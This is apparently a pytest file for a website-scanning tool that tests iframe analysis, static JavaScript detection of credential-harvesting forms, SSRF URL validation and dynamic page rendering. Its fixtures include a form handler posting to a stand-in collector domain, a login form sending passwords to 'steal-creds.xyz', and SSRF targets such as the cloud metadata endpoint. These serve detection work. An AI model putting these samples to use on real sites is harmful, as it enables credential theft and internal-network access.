"""
Stage 6 & 7 Tests: Iframe Intelligence (Phase 6), Static JS Analysis (Phase 7),
and Sandboxed Dynamic Inspection (Phase 5).
"""

import os
import sys
import httpx

ROOT_DIR = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
if ROOT_DIR not in sys.path:
    sys.path.insert(0, ROOT_DIR)

from website_intelligence.dynamic_inspector import (
    DynamicInspectionResult,
    validate_browser_request_url,
)
from website_intelligence.evidence_engine import inspect_html_snapshot, inspect_website_static
from website_intelligence.fetcher import SafeWebsiteFetcher
from website_intelligence.iframe_analyzer import analyze_iframes
from website_intelligence.js_analyzer import analyze_static_javascript
from website_intelligence.models import InspectionCompletenessStatus


def public_dns(host: str, port: int):
    return ["93.184.216.34"]


def test_iframe_analyzer_recognizes_google_forms_and_cross_origin_isolation():
    html = """
    <html><body>
      <iframe src="https://docs.google.com/forms/d/e/1FAIpQL/viewform" title="Survey" sandbox="allow-scripts allow-forms"></iframe>
      <iframe src="/local-widget.html" name="local_frame"></iframe>
    </body></html>
    """
    frames = analyze_iframes(html, "https://example.org/survey")
    assert len(frames) == 2
    assert frames[0].provider == "Google Forms"
    assert frames[0].is_same_origin is False
    assert frames[0].inspection_status == "CROSS_ORIGIN_CONTENT_NOT_INSPECTED"
    assert frames[0].sandbox == ["allow-scripts", "allow-forms"]

    assert frames[1].is_same_origin is True
    assert frames[1].inspection_status == "SAME_ORIGIN_EMBEDDED"


def test_static_js_analyzer_detects_external_fetch_and_avoids_benign_fp():
    bad_html = """
    <html><body>
      <script src="https://cdn.example.net/app.min.js"></script>
      <script>
        const f = document.createElement('form');
        f.onsubmit = function() {
          fetch('https://collector.evil-domain.xyz/harvest', { method: 'POST' });
        };
      </script>
    </body></html>
    """
    js_bad = analyze_static_javascript(bad_html, "https://example.com/login")
    assert js_bad.external_script_count == 1
    assert js_bad.dynamic_form_creation_detected is True
    assert js_bad.submit_handler_detected is True
    assert "collector.evil-domain.xyz" in js_bad.observable_fetch_destinations
    assert any(f["type"] == "EXTERNAL_JS_SUBMISSION_DESTINATION" for f in js_bad.findings)

    benign_html = """
    <html><body>
      <script src="/static/vendor1.min.js"></script>
      <script src="/static/vendor2.min.js"></script>
      <script>console.log("Analytics ready");</script>
    </body></html>
    """
    js_ok = analyze_static_javascript(benign_html, "https://example.com/")
    assert js_ok.external_script_count == 2
    assert len(js_ok.findings) == 0


def test_dynamic_browser_ssrf_request_validator():
    assert validate_browser_request_url("http://127.0.0.1/admin", dns_resolver=public_dns) is False
    assert validate_browser_request_url("http://169.254.169.254/latest/meta-data/", dns_resolver=public_dns) is False
    assert validate_browser_request_url("file:///C:/Windows/System32/drivers/etc/hosts", dns_resolver=public_dns) is False
    assert validate_browser_request_url("https://example.com/app.js", dns_resolver=public_dns) is True


def test_dynamic_spa_hydration_extracts_js_generated_form():
    spa_shell = "<html><body><div id='root'></div><script src='/app.js'></script></body></html>"
    hydrated_dom = """
    <html><head><title>Portal Login</title></head><body>
      <div id="root">
        <form id="dyn-login" action="https://steal-creds.xyz/api" method="post">
          <label for="e">Email</label><input id="e" type="email" name="email" />
          <label for="p">Password</label><input id="p" type="password" name="password" />
          <button type="submit">Login</button>
        </form>
      </div>
    </body></html>
    """

    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, headers={"Content-Type": "text/html"}, text=spa_shell)

    fetcher = SafeWebsiteFetcher(dns_resolver=public_dns, transport=httpx.MockTransport(handler))

    # 1. Without dynamic inspection: PARTIAL / UNVERIFIED_INCOMPLETE
    r_static = inspect_website_static("https://example.com/spa", fetcher=fetcher, include_dynamic=False)
    assert r_static.inspection.inspection_completeness == InspectionCompletenessStatus.PARTIAL
    assert r_static.risk.verdict == "UNVERIFIED_INCOMPLETE"

    # 2. With dynamic runner returning hydrated DOM: COMPLETE_WITH_DYNAMIC_CONTENT & detects form
    def fake_dynamic(url: str) -> DynamicInspectionResult:
        return DynamicInspectionResult(
            attempted=True,
            dynamic_content_inspected=True,
            rendered_html=hydrated_dom,
            final_url=url,
            status_reason="Dynamic DOM rendered in isolated browser context.",
        )

    r_dyn = inspect_website_static(
        "https://example.com/spa",
        fetcher=fetcher,
        include_dynamic=True,
        dynamic_runner=fake_dynamic,
    )
    assert r_dyn.inspection.inspection_completeness == InspectionCompletenessStatus.COMPLETE_WITH_DYNAMIC_CONTENT
    assert r_dyn.inspection.dynamic_content_inspected is True
    assert len(r_dyn.forms) == 1
    assert r_dyn.risk.verdict == "CRITICAL RISK"
